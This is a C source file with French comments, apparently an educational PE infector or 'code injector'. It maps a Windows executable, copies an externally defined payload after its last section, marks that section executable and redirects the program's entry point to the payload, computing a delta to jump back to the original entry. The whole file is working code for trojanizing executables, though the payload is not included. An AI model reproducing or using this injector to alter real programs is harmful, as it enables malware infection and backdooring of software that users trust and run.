#include <windows.h>
#include <stdio.h>
#include <string.h>

extern char payload[];
extern char __begin_of_code;
extern LONGLONG __end_of_code;
extern LONGLONG delta;

int main(int ac, char **av)
{
    if (ac != 2)
    {
        printf("Usage : %s EXE_FILE\n", av[0]);
        exit(2600);
    }

    char *file = av[1];
    HANDLE hFile;
    printf("CODE D'INJECTOR\n");

    hFile = CreateFile(av[1], GENERIC_WRITE | GENERIC_READ, 0, NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("CreateFile()... ERROR\n");
        return (-1);
    }
    printf("CreateFile()... SUCCESS\n");

    DWORD sizeOfCode = (DWORD)((PUCHAR)&__end_of_code + sizeof(LONGLONG) - (PUCHAR)&__begin_of_code); 

    DWORD dwFileSize = GetFileSize(hFile, NULL);
    DWORD dwNewFileSize = dwFileSize + sizeOfCode; 
    HANDLE hMapFile = CreateFileMapping(
        hFile,
        NULL,
        PAGE_READWRITE,
        0, // high
        dwNewFileSize, // low
        NULL
    );

    if (hMapFile == NULL)
    {
        DWORD err = GetLastError();
        printf("Erreur de CreateFileMapping: %d\n", err);
        return err;
    }

    PUCHAR lpMapAdr = (PUCHAR)MapViewOfFile(
        hMapFile,
        FILE_MAP_ALL_ACCESS,
        0,
        0,
        0 
    );
    
    // Vérifier les signatures du fichier PE
    printf("%c%c\n", ((PCHAR)lpMapAdr)[0], ((PCHAR)lpMapAdr)[1]); // Doit afficher "MZ"
    
    PIMAGE_DOS_HEADER pDosHeader = (PIMAGE_DOS_HEADER)lpMapAdr;
    PIMAGE_NT_HEADERS64 pNtHeader = (PIMAGE_NT_HEADERS64)(lpMapAdr + pDosHeader->e_lfanew);
    printf("%s\n", (LPCSTR)((PUCHAR)pNtHeader)); // Doit afficher "PE"

    // Trouver le début de la table des sections
    PIMAGE_SECTION_HEADER pSectionHeader = (PIMAGE_SECTION_HEADER)
        ((PUCHAR)pNtHeader + sizeof(IMAGE_NT_HEADERS64));
    
    // Trouver la dernière section de l'exécutable
    PIMAGE_SECTION_HEADER pLastSection = (PIMAGE_SECTION_HEADER)
        ((PUCHAR)pSectionHeader + (pNtHeader->FileHeader.NumberOfSections - 1) * sizeof(IMAGE_SECTION_HEADER));
    
    printf("Last Section Name:%s\n", pLastSection->Name);
    
    DWORD OldEntry = pNtHeader->OptionalHeader.AddressOfEntryPoint;
    DWORD szData = pLastSection->SizeOfRawData;
    DWORD NewEntry = pLastSection->VirtualAddress + szData;
    LONGLONG forDelta = (LONGLONG)OldEntry - (LONGLONG)NewEntry;

    DWORD oldProtect;
    VirtualProtect(&delta, 4096, PAGE_READWRITE, &oldProtect);
    delta = forDelta;
    __end_of_code = (LONGLONG)sizeOfCode;
    
    printf("LAST VIRTADR %x\n", pLastSection->VirtualAddress);
    printf("LAST POINT2RAW %x\n", pLastSection->PointerToRawData);
    printf("OldEntry %x NewEntry %x\n", OldEntry, NewEntry);
    printf("PAYLOAD SIZE %d\n", sizeOfCode);
    printf("DELTA value calculated: %lld\n", forDelta);
    
    // Calculer l'adresse réelle où copier le payload dans le fichier mappé
    // (File Offset = PointerToRawData + SizeOfRawData)
    PUCHAR dstCpy = lpMapAdr + pLastSection->PointerToRawData + pLastSection->SizeOfRawData;
    
    // Copier le payload combiné (ASM + C) de l'injecteur vers la cible.
    memcpy(dstCpy, payload, sizeOfCode); // Source de la copie est le début de la payload dans l'injecteur.
    
    // Mettre à jour les propriétés de la dernière section
    // Rendre la section exécutable
    pLastSection->Characteristics |= IMAGE_SCN_MEM_EXECUTE;
    // Augmenter la taille sur le disque
    pLastSection->SizeOfRawData += sizeOfCode;
    // Augmenter la taille en mémoire (taille virtuelle)
    pLastSection->Misc.VirtualSize += sizeOfCode;

    // Mettre à jour le point d'entrée de l'exécutable pour qu'il pointe vers notre payload.
    // C'est la RVA (Relative Virtual Address) de notre payload dans la cible.
    pNtHeader->OptionalHeader.AddressOfEntryPoint = NewEntry;

    // Écrire les modifications de la mémoire vers le fichier sur le disque
    if (!FlushViewOfFile(lpMapAdr, dwNewFileSize))
    {
        DWORD err = GetLastError();
        printf("Erreur de FlushViewOfFile: %d\n", err);
        return err;
    }

    // Libérer les ressources
    UnmapViewOfFile(lpMapAdr);
    
    if ((CloseHandle(hFile)) == 0) {
        printf("CloseHandle()... ERROR\n");
        return (-1);
    }
    
    printf("Injection reussie !\n");

    return 0;
}